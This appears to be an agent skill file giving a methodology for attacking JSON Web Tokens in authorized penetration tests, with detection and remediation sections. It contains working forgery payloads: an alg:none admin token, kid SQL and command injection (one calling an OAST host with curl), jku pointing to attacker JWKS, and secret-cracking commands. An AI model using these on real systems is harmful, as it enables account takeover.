---
name: godmode-jwt
description: "JSON Web Token attacks for authorized web/API/mobile testing: forge and tamper with JWTs via alg:none, RS256->HS256 algorithm confusion (public key as HMAC secret), weak HMAC-secret cracking (hashcat/jwt_tool), kid header injection (path traversal, SQLi, command), jku/x5u header SSRF to attacker JWKS, JWKS spoofing, claim tampering (sub/role/admin), expiry and replay, and ES256 psychic-signature (CVE-2022-21449) issues. Covers token discovery, header/claim decoding, key sourcing, jwt_tool automation and Burp JWT Editor. Load when a session, bearer, access, id, or refresh token is a JWT (eyJ...), or when triaging a suspected JWT auth flaw."
version: "1.2.0"
last_verified: "2026-12-31"
category: auth
surface: "Web / API / mobile token-based authentication"
severity: critical
difficulty: intermediate
triggers:
  - "jwt"
  - "json web token"
  - "jwt_tool"
  - "alg none"
  - "algorithm confusion"
  - "rs256 hs256"
  - "kid injection"
  - "jku header"
  - "jwks spoofing"
  - "bearer token eyJ"
tags:
  - jwt
  - authentication
  - token
  - crypto
  - auth
mitre:
  - T1550.001
  - T1606.001
  - T1552
cwe:
  - CWE-347
  - CWE-345
  - CWE-287
owasp:
  - "A07:2021"
  - "A07:2025"
  - "A02:2021"
  - "A04:2025"
  - "WSTG-SESS-10"
capec:
  - CAPEC-473
tools:
  - jwt_tool
  - hashcat
  - burp-suite
  - jwt-editor
  - john
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-auth-bypass
  - godmode-session-attacks
  - godmode-oauth
  - godmode-mfa-bypass
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — JWT attacks"
    url: "https://portswigger.net/web-security/jwt"
    kind: docs
  - title: "jwt_tool — ticarpi (toolkit + wiki)"
    url: "https://github.com/ticarpi/jwt_tool"
    kind: tool
  - title: "Black Hat USA 2023 — Three New Attacks Against JSON Web Tokens (Tom Tervoort)"
    url: "https://i.blackhat.com/BH-US-23/Presentations/US-23-Tervoort-Three-New-Attacks-Against-JSON-Web-Tokens-whitepaper.pdf"
    date: "2023-08"
    kind: talk
  - title: "NVD — CVE-2022-21449 (ECDSA 'Psychic Signatures' in Java)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2022-21449"
    date: "2022-04"
    kind: cve
  - title: "PentesterLab — Another JWT Algorithm Confusion: CVE-2024-54150"
    url: "https://pentesterlab.com/blog/another-jwt-algorithm-confusion-cve-2024-54150"
    date: "2024"
    kind: writeup
  - title: "HackTricks — JWT / JSON Web Token vulnerabilities"
    url: "https://book.hacktricks.xyz/pentesting-web/hacking-jwt-json-web-tokens"
    kind: research
  - title: "RFC 8725 — JSON Web Token Best Current Practices"
    url: "https://www.rfc-editor.org/rfc/rfc8725.html"
    date: "2020-02"
    kind: standard
  - title: "Intigriti — Exploiting JWT vulnerabilities: a complete guide"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-jwt-vulnerabilities"
    date: "2024"
    kind: research
  - title: "INCIBE-CERT — CVE-2026-44699 (LibJWT zero-length HMAC key via alg-less JWK)"
    url: "https://www.incibe.es/en/incibe-cert/early-warning/vulnerabilities/cve-2026-44699"
    date: "2026"
    kind: cve
  - title: "PortSwigger Web Security Academy — Algorithm confusion attacks (deriving public keys with sig2n)"
    url: "https://portswigger.net/web-security/jwt/algorithm-confusion"
    kind: docs
  - title: "silentsignal/rsa_sign2n — RSA public key recovery from two signatures"
    url: "https://github.com/silentsignal/rsa_sign2n"
    kind: tool
  - title: "NVD — CVE-2026-22817 (Hono JWK/JWKS middleware algorithm confusion)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2026-22817"
    date: "2026-01-13"
    kind: cve
  - title: "Tenable WAS — JWT signature bypass via kid SQL injection (plugin 115299)"
    url: "https://www.tenable.com/plugins/was/115299"
    kind: advisory
---

# JWT Attacks — Offensive Testing Methodology

JSON Web Tokens are self-contained bearer credentials: the server trusts them only because of a signature it can verify. Every high-impact JWT bug is a way to make the server accept a token it should have rejected — because signature verification is skipped, uses the wrong algorithm, trusts attacker-chosen keys, or is cryptographically broken. Get this right once and you forge any identity, including `admin`.

> **Authorization:** Only test tokens issued to you within a written, authorized scope (signed engagement, bug-bounty policy, your own lab, or a CTF). Forging a token to access another user's data is account takeover — prove it with your own test accounts and a minimal, non-destructive read. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find the token.** Look in `Authorization: Bearer eyJ...`, cookies, `localStorage`/`sessionStorage`, request bodies, WebSocket frames, and mobile app traffic. A JWT is three base64url parts separated by dots.
2. **Decode header + payload.** Note `alg`, `kid`, `jku`, `x5u`, `jwk`, `typ`; and claims `sub`, `role`/`is_admin`/`scope`, `iss`, `aud`, `exp`, `iat`.
3. **Baseline the verifier.** Send the token (a) unchanged, (b) with a tampered payload and the *same* signature, (c) with the signature stripped. What the server accepts tells you how weak verification is.
4. **Attack the signature**, in cost order: `alg:none` -> tampered-sig acceptance -> weak-secret crack -> algorithm confusion -> header-injection (kid/jku/x5u/jwk) -> algorithm-specific crypto bugs.
5. **Forge the privileged token** (change `role`/`sub`), replay, and prove impact with a safe authenticated read.
6. **Write up** with the exact broken check and remediation (`godmode-reporting` equivalents in `## Remediation`).

---

## Reconnaissance & Surface Mapping

```bash
# Decode without verifying (jwt_tool does this + flags issues)
python3 jwt_tool.py "$JWT"

# Manual decode (base64url, add padding)
echo "$JWT" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null   # header
echo "$JWT" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null   # payload
```

Catalog these header fields — each is an attack door:

| Header | Meaning | Attack |
|---|---|---|
| `alg` | signature algorithm | `none`, confusion (RS256->HS256) |
| `kid` | key identifier | path traversal, SQLi, command injection |
| `jku` | URL to JWKS | SSRF to attacker-hosted keys |
| `x5u` | URL to X.509 cert | SSRF + attacker cert |
| `jwk` | embedded public key | self-signed key injection |
| `x5c` | embedded cert chain | self-signed cert injection |

If the app exposes a JWKS endpoint (often `/.well-known/jwks.json`, `/jwks`, `/oauth/jwks`), fetch it — that public key is the input to the algorithm-confusion attack.

---

## Detection & Triage

Three cheap probes decide almost everything. Keep your own valid token as the baseline.

```text
# PROBE 1 — Does it verify the signature at all?
#   Tamper one payload byte (e.g. "user" -> "user"+space), keep the original signature.
#   Accepted  -> verification is effectively off (treat as alg:none-class). CRITICAL.
#   Rejected  -> verification is on; continue.

# PROBE 2 — alg:none family
#   Set header alg to "none" and send an empty signature (third part blank, keep trailing dot).
#   Try: none, None, NONE, nOnE  (case filters are common and bypassable)
#   Accepted -> forge anything with no key.

# PROBE 3 — Which algorithm is actually enforced?
#   RS256/ES256 token + JWKS present -> try algorithm confusion.
#   HS256 token -> try weak-secret crack.
#   ES256/ES384/ES512 -> test for the psychic-signature / null-signature class.

# PROBE 4 — Header key-source surface
#   kid present?  -> path-traversal/SQLi/command sinks (Section 4).
#   jku/x5u present or accepted? -> SSRF to attacker JWKS (Section 5).
#   jwk/x5c honored? -> self-signed key injection (Section 6).

# PROBE 5 — Parser / claim differential
#   Duplicate a claim ({"role":"user","role":"admin"}); if privilege flips, signer and app
#   read different occurrences (last-key-wins). See bypasses.md §5.
```

Decision tree (choose the cheapest path that the baseline allows):

```text
Probe 1 accepted (tamper + keep sig)         -> verification off. Forge freely. CRITICAL. STOP.
else Probe 2 accepted (alg:none family)      -> forge with no key. STOP.
else alg == HS*                              -> crack secret OFFLINE (Section 3). zero target noise.
else alg == RS*/ES* AND public key obtainable-> algorithm confusion RS->HS (Section 2).
     | no JWKS exposed                        -> derive public key from 2 tokens (sig2n / rsa_sign2n).
else kid present                             -> kid injection: /dev/null empty-key > SQLi > path (Section 4).
else jku/x5u honored                         -> host attacker JWKS, SSRF the fetch (Section 5).
else jwk/x5c honored                         -> embed self-signed key (Section 6).
else alg == ES* on a Java 15-18 backend      -> psychic signature (r=0,s=0) (Section 7).
else                                          -> claim/parser differential + replay (bypasses.md).
```

---

## Exploitation

### 1. `alg: none` (unsigned token accepted)

The server treats `none` as "already verified." Build a token with the header `{"alg":"none","typ":"JWT"}`, your tampered payload, and **no** signature.

```bash
# jwt_tool: tamper a claim and emit an alg:none variant
python3 jwt_tool.py "$JWT" -X a                 # 'a' = alg:none exploit (emits none/None/NONE/nOnE)
python3 jwt_tool.py "$JWT" -T                    # interactive tamper, then choose none
```

```text
# Manual — note the trailing dot and empty signature
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

Many libraries only block lowercase `none`; try the mixed-case variants.

### 2. Algorithm confusion — RS256 -> HS256 (public key as HMAC secret)

The server verifies RS256 with an RSA **public** key. If it can be tricked into treating the token as HS256, it will call `HMAC-SHA256(publicKey, message)` to verify — and the public key is not secret. You sign with it; the server verifies with it.

```bash
# 1. Obtain the public key.
#    - JWKS endpoint: GET /.well-known/jwks.json  (n,e -> construct PEM)
#    - docs / mobile app bundle, or derive it from two RS* tokens with PortSwigger's sig2n
#      (wrapper of silentsignal/rsa_sign2n; jwt_tool has no two-token recovery):
docker run --rm -it portswigger/sig2n "$JWT1" "$JWT2"   # candidate keys + one test token each
# 2. jwt_tool algorithm-confusion mode:
python3 jwt_tool.py "$JWT" -X k -pk public.pem   # 'k' = key confusion, sign HS256 with public.pem
# 3. Same, with a tampered claim:
python3 jwt_tool.py "$JWT" -X k -pk public.pem -I -pc role -pv admin
```

Burp **JWT Editor**: load the RSA public key as a *symmetric* HMAC key (Base64-encode the exact PEM bytes), change `alg` to HS256, edit claims, "Sign" with that key. The exact byte representation of the public key matters — a trailing newline or PEM vs DER mismatch breaks the HMAC. If you only have `n`/`e` from JWKS, derive the PEM; PortSwigger's `sig2n` (from `rsa_sign2n`) derives candidate public keys from two valid RS* tokens when no JWKS is exposed; the candidate whose test token the server accepts is the real key.

### 3. Weak HMAC secret cracking (HS256/384/512)

If the token is HS-signed with a guessable secret, crack it offline — zero requests to the target.

```bash
# jwt_tool dictionary attack
python3 jwt_tool.py "$JWT" -C -d /path/to/wordlist.txt

# hashcat mode 16500 = JWT
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
hashcat -a 3 -m 16500 jwt.txt ?a?a?a?a?a?a       # brute short secrets

# john
john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
```

Once cracked, sign a forged token with the recovered secret (`jwt_tool ... -S hs256 -p 'secret'`). Default/framework secrets (`secret`, `your-256-bit-secret`, `changeme`, the app name) are worth trying first.

### 4. `kid` header injection

`kid` tells the server which key to load. If it's used to build a file path, DB lookup, or command, you can control the key the server verifies with.

```text
# Path traversal to a predictable-content file -> sign with that file's bytes as the HMAC secret.
# A classic: point kid at an empty / all-zero / predictable file.
{"alg":"HS256","kid":"../../../../../../dev/null"}      # key = "" -> sign with an empty secret (or a single null byte, AA== in JWT Editor, if the lib rejects empty keys)
{"alg":"HS256","kid":"/dev/null"}
{"alg":"HS256","kid":"../../../../etc/hostname"}        # if content is readable/guessable

# SQL injection in kid: make the key lookup return an attacker-known value via UNION
{"alg":"HS256","kid":"nonexistent' UNION SELECT 'attackerkey'-- -"}   # then sign with 'attackerkey'

# OS command injection (rare) if kid is shelled out
{"alg":"HS256","kid":"key.pem; curl http://oast..."}
```

`/dev/null` -> empty-string key is the highest-value variant: sign the forged token with an empty HMAC secret.

### 5. `jku` / `x5u` header SSRF -> attacker JWKS

If the verifier fetches keys from the URL in `jku` (JWKS) or `x5u` (X.509), host your own key set and point the header at it.

```text
# Attacker-hosted JWKS at https://attacker.oast/jwks.json contains a public key
# whose private key you hold. Set header:
{"alg":"RS256","kid":"attacker-key-1","jku":"https://attacker.oast/jwks.json"}
# then sign with your matching private key.
```

Verifiers often allowlist a host but parse URLs loosely — bypass with:

```text
jku=https://trusted.example.com@attacker.oast/jwks.json       # userinfo trick
jku=https://attacker.oast/jwks.json#@trusted.example.com
jku=https://trusted.example.com.attacker.oast/jwks.json       # suffix match flaw
# Or chain an open redirect / SSRF on the trusted host to reach your JWKS.
```

jwt_tool: `-X s -ju <your-jwks-url>` (jku spoof; it writes the JWKS you then host) and `-X i` (jwk header injection) automate the token side; you still host the JWKS.

### 6. `jwk` / `x5c` self-signed key injection

Some libraries trust a public key embedded directly in the header. Generate a keypair, embed your public key in the `jwk` (or cert chain in `x5c`), and sign with your private key.

```bash
python3 jwt_tool.py "$JWT" -X i        # inject a self-generated jwk into the header and re-sign
```

### 7. Algorithm-specific crypto bugs

- **ES256/384/512 "psychic signatures" (CVE-2022-21449):** vulnerable Java (15–18) accepted an ECDSA signature of `(r=0, s=0)`, i.e. a blank/zero signature, as valid. If the target verifies ECDSA JWTs on a vulnerable JVM, a zeroed signature forges any token. Test with a zero `r`/`s` signature.
- **Null / empty signature on asymmetric algs:** independent of the above, try an empty third segment against RS/ES verifiers — broken libraries have skipped the check. jwt_tool: `-X p` (psychic), `-X n` (null signature), `-X b` (blank HMAC password).
- **Tervoort, "Three New Attacks Against JSON Web Tokens" (Black Hat USA 2023):**
  1. *Sign/encrypt confusion* — a library that also accepts JWE decrypts a token you encrypted to the server's RSA **public** key and treats it as authentic (Authlib < 1.1.0, JWCrypto < 1.4, jwx < 0.12.0 per the paper). Test: when the token is RS*-signed, send a compact JWE (5 segments, `alg` RSA-OAEP) carrying your claims.
  2. *Polyglot token* — python-jwt < 3.3.4 (CVE-2022-39227) parsed the compact form itself but let jwcrypto verify the JSON serialization, so the verified payload and the payload used differ.
  3. *"Billion hashes" DoS* — JWE `PBES2-*` with a huge `p2c` iteration count makes PBKDF2 run before the tag check fails (npm `jose`, CVE-2022-36083; jose-jwt < 4.1). Prove with a modest `p2c` and a timing delta only.
  Payload shapes: [`arsenal.md`](arsenal.md) section 9.

### Claim tampering & replay

Once you control the signature, change what matters: `role`/`is_admin`/`scope`/`groups` for privilege escalation; `sub`/`user_id`/`email` for identity swap (cross-account access). For replay, check whether `exp` is enforced (send an expired token) and whether tokens are single-use or `jti` is tracked.

---

## Payload Arsenal

The curated set below covers the common path; the **full copy-paste arsenal** — every `alg:none` variant, RS/ES->HS confusion recipe, `kid` traversal/SQLi/command sinks, `jku`/`x5u` allowlist bypasses, `jwk`/`x5c` injection, crypto-bug payloads, claim-tampering target list, and the complete jwt_tool/hashcat recipe sheet — is in [`arsenal.md`](arsenal.md). Load it when you need the exhaustive variants for a specific header/verifier.

```text
# alg:none family (empty signature, keep trailing dot)
{"alg":"none"} {"alg":"None"} {"alg":"NONE"} {"alg":"nOnE"}    header.payload.
# kid -> empty HMAC key (sign HS256 with "")
{"alg":"HS256","kid":"../../../../../../dev/null"}
# kid SQLi -> known key
{"alg":"HS256","kid":"x' UNION SELECT 'attackerkey'-- -"}
# jku SSRF to attacker JWKS (sign with your private key)
{"alg":"RS256","kid":"atk","jku":"https://oast/jwks.json"}
# RS256->HS256 confusion (sign HS256 with the RSA PUBLIC key bytes)
python3 jwt_tool.py "$JWT" -X k -pk public.pem
# ES* psychic signature (Java 15-18): r=0,s=0 zeroed signature
# claim escalation
"role":"admin"  "is_admin":true  "scope":"admin"  "sub":"<victim-id>"
```

## Bypass Playbook

JWT bugs are verification-logic flaws, not WAF-payload problems — the "bypass" makes the verify path do the wrong thing. High-signal moves (full set, each tied to the defense it defeats, in [`bypasses.md`](bypasses.md)):

- **`alg:none` filters:** mixed case (`None`/`NONE`/`nOnE`), key reorder/whitespace, strip `alg` / `{"alg":null}` for dispatch type-confusion, non-empty garbage sig under `none`.
- **Confusion acceptance:** if HS256 is rejected, try HS384/HS512; match exact public-key bytes (PEM±trailing `\n`, DER, PKCS#1 vs PKCS#8).
- **`jku`/`x5u` host allowlist:** userinfo `@`, fragment `#`, suffix `trusted.oast`, encoded `%2f..%2f`, or chain an in-scope open redirect on the trusted host.
- **`kid` sanitizers:** `....//` nested traversal, URL/double-URL encoding, SQLi-WAF evasion on the key-lookup query.
- **Parser/claim differential:** duplicate claims (last-key-wins), type juggling (`"admin":1`), Unicode/case in role checks.
- **Replay:** remove `exp`, stack clock-skew leeway, or race a single-use `jti` with parallel requests.

Cross-surface WAF evasion lives in `godmode-waf-bypass`; SSRF egress tricks for the `jku` fetch in `godmode-ssrf`.

---

## Current Techniques & Recent CVEs

Verify every CVE number and affected version against the vendor advisory before reporting — do not cite from memory.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-05 | **CVE-2026-44699 (LibJWT)** — an RSA JWK with no `alg` is accepted as the key for an HS256/384/512 token; on the OpenSSL backend HMAC then runs with a **zero-length key**, so forging needs no secret | libjwt 3.0.0 to 3.3.2 (fixed 3.3.3) | cvelistV5 / INCIBE-CERT |
| 2026-01 | **CVE-2026-22817 / CVE-2026-22818 (Hono)** — JWK/JWKS JWT middleware let the token header's `alg` drive verification when the selected JWK had no `alg`: algorithm confusion, forged tokens in some configs; fixed 4.11.4 | Hono < 4.11.4 | cvelistV5 records (GitHub CNA) |
| 2025-10 | **CVE-2025-61152 (python-jose `alg:none`)** — **disputed**: the record notes all parties agree it only occurs with `verify_signature: False` | apps that disable verification | do not cite as a library bug; the real finding is the app's verify-off config |
| 2022-04 | **CVE-2022-21449 "Psychic Signatures"** — ECDSA `(0,0)` accepted as valid | Java 15–18 verifying ES256/384/512 JWTs | Blank signature forges any ES* token — NVD |
| 2023-08 | **Three New Attacks on JWT** — sign/encrypt confusion (JWE to the public key), polyglot JWS (CVE-2022-39227), PBES2 `p2c` "billion hashes" DoS (CVE-2022-36083) | JOSE libs that accept JWE/JSON serialization/PBES2 by default | Tervoort (Secura), Black Hat USA 2023 whitepaper |
| 2024 | **CVE-2024-54150 (cjwt)** — algorithm-confusion token forgery, fixed 2.3.0 | apps embedding cjwt | PentesterLab write-up; verify version range |
| ongoing | **`kid` SQL injection -> signature bypass** — kid value reaches a key-lookup query; UNION a known key, sign with it | apps using `kid` as a DB key selector | Tenable WAS plugin 115299 documents the pattern |
| ongoing | **Mixed-case `none`** (`None`/`NONE`/`nOnE`) past naive filters | libs blocking only lowercase | RFC 8725 explicitly warns |
| ongoing | **RS256->HS256 confusion** where one verify function accepts multiple alg families with the same key store | any dual-algorithm verifier | the single most reliable JWT forgery in the wild |

---

## Proving Impact (Safe PoC)

- Forge a token for **your own second test account** elevated to a higher role, then perform one **read-only** privileged action (e.g. load an admin-only page that returns your own tenant's config). Screenshot request + response + the decoded forged token.
- For identity swap, forge a token for a second account *you control* and show cross-account access between your two accounts — never a real user.
- Do not change passwords, delete data, or move money to "prove" it. Note the exact broken verification step for the report.

---

## Detection / Defender View

- **In logs:** tokens with `alg:none` or sudden `alg` changes for a given client; `kid` values containing `../`, `/dev/`, SQL meta-characters, or shell characters; `jku`/`x5u` pointing at non-allowlisted or external hosts; outbound fetches from the auth service to unexpected URLs (JWKS SSRF); spikes of 401s followed by a 200 (secret-cracking / forge success).
- **Signatures/queries:** alert on `"alg":"none"` and mixed-case variants in token headers; alert on any `jku`/`x5u` host not in the allowlist; monitor the auth service's egress for JWKS fetches to new hosts; detect repeated identical requests with incrementing/forged `sub` claims.
- **Hunt:** valid signature but claim set inconsistent with what the IdP issues (e.g. `role:admin` for a user never granted it); tokens verified by a JVM in the CVE-2022-21449 range; the app's verify path accepting more than one `alg` family.

## Remediation

- **Pin the algorithm.** Verify against an explicit allowlist (e.g. RS256 only); never let the token's `alg` header choose the verification algorithm. Reject `none`.
- **Separate key types.** Use distinct key material and code paths for HMAC vs RSA/EC so a public key can never be used as an HMAC secret.
- **Don't trust header-supplied keys.** Ignore or strictly allowlist `jku`/`x5u`; do not resolve `jwk`/`x5c` from the token — load keys only from a locally configured, trusted JWKS. Validate `kid` against a fixed key map; never use it as a file path, query, or command.
- **Strong secrets.** HMAC secrets ≥256 bits of entropy, randomly generated, rotated; never framework defaults.
- **Validate claims.** Enforce `exp`, `nbf`, `iss`, `aud`; track `jti` for replay-sensitive flows; keep token lifetimes short.
- **Patch the stack.** Use JOSE libraries patched for CVE-2022-21449 and current advisories; follow RFC 8725.

## Engagement Cheatsheet

```bash
# 1. decode + auto-scan
python3 jwt_tool.py "$JWT"
# 2. probes
#    tamper-payload+keep-sig | alg:none (none/None/NONE/nOnE) | which alg enforced?
python3 jwt_tool.py "$JWT" -X a          # alg:none
# 3. branch
python3 jwt_tool.py "$JWT" -C -d wordlist.txt            # HS* weak secret
hashcat -m 16500 jwt.txt rockyou.txt
python3 jwt_tool.py "$JWT" -X k -pk public.pem           # RS256->HS256 confusion
python3 jwt_tool.py "$JWT" -X s -ju https://oast/jwks.json  # jku spoof; host the JWKS it writes
python3 jwt_tool.py "$JWT" -X i                          # jwk header injection
#    kid: {"kid":"../../../../dev/null"} -> sign HS256 with empty secret
# 4. forge privileged token for YOUR test account, do one safe read, screenshot
```

## Pitfalls & OPSEC

- The `none` token **must** keep the trailing dot with an empty signature; a missing dot is a different (often rejected) shape.
- Algorithm confusion fails silently on byte mismatch — match the public key's exact PEM/DER bytes, including or excluding the trailing newline.
- `exp` rejection is not "the attack failed" — it means replay protection works; re-issue a fresh forged token.
- base64url, not standard base64: translate `-_` -> `+/` and pad before decoding, or you'll misread claims.
- Offline cracking is zero-noise; on-target probing (none/confusion) generates 401 bursts — throttle to stay within engagement noise limits.
- Don't forge against real users' identities to demonstrate; use two accounts you own.

## Key References

- CWE-347 (improper signature verification), CWE-345, CWE-287; OWASP A07:2021/A07:2025, A02:2021/A04:2025, WSTG-SESS-10; CAPEC-473; ATT&CK T1550.001, T1606.001.
- PortSwigger Web Security Academy — JWT attacks — https://portswigger.net/web-security/jwt
- jwt_tool (ticarpi) — https://github.com/ticarpi/jwt_tool
- Tervoort, "Three New Attacks Against JSON Web Tokens," Black Hat USA 2023 — https://i.blackhat.com/BH-US-23/Presentations/US-23-Tervoort-Three-New-Attacks-Against-JSON-Web-Tokens-whitepaper.pdf
- NVD — CVE-2022-21449 — https://nvd.nist.gov/vuln/detail/CVE-2022-21449
- PortSwigger — Algorithm confusion: deriving public keys from existing tokens (sig2n) — https://portswigger.net/web-security/jwt/algorithm-confusion
- silentsignal/rsa_sign2n — https://github.com/silentsignal/rsa_sign2n
- CVE-2026-22817 / CVE-2026-22818 (Hono JWK alg confusion) — https://nvd.nist.gov/vuln/detail/CVE-2026-22817
- PentesterLab — CVE-2024-54150 algorithm confusion — https://pentesterlab.com/blog/another-jwt-algorithm-confusion-cve-2024-54150
- INCIBE-CERT — CVE-2026-44699 (LibJWT zero-length HMAC key) — https://www.incibe.es/en/incibe-cert/early-warning/vulnerabilities/cve-2026-44699
- Tenable WAS — JWT signature bypass via kid SQLi (plugin 115299) — https://www.tenable.com/plugins/was/115299
- Intigriti — Exploiting JWT vulnerabilities: a complete guide — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-jwt-vulnerabilities
- RFC 8725 — JWT Best Current Practices — https://www.rfc-editor.org/rfc/rfc8725.html
- HackTricks — JWT attacks — https://book.hacktricks.xyz/pentesting-web/hacking-jwt-json-web-tokens
- Companion files: [`arsenal.md`](arsenal.md) (full payload set), [`bypasses.md`](bypasses.md) (verifier/filter bypasses).
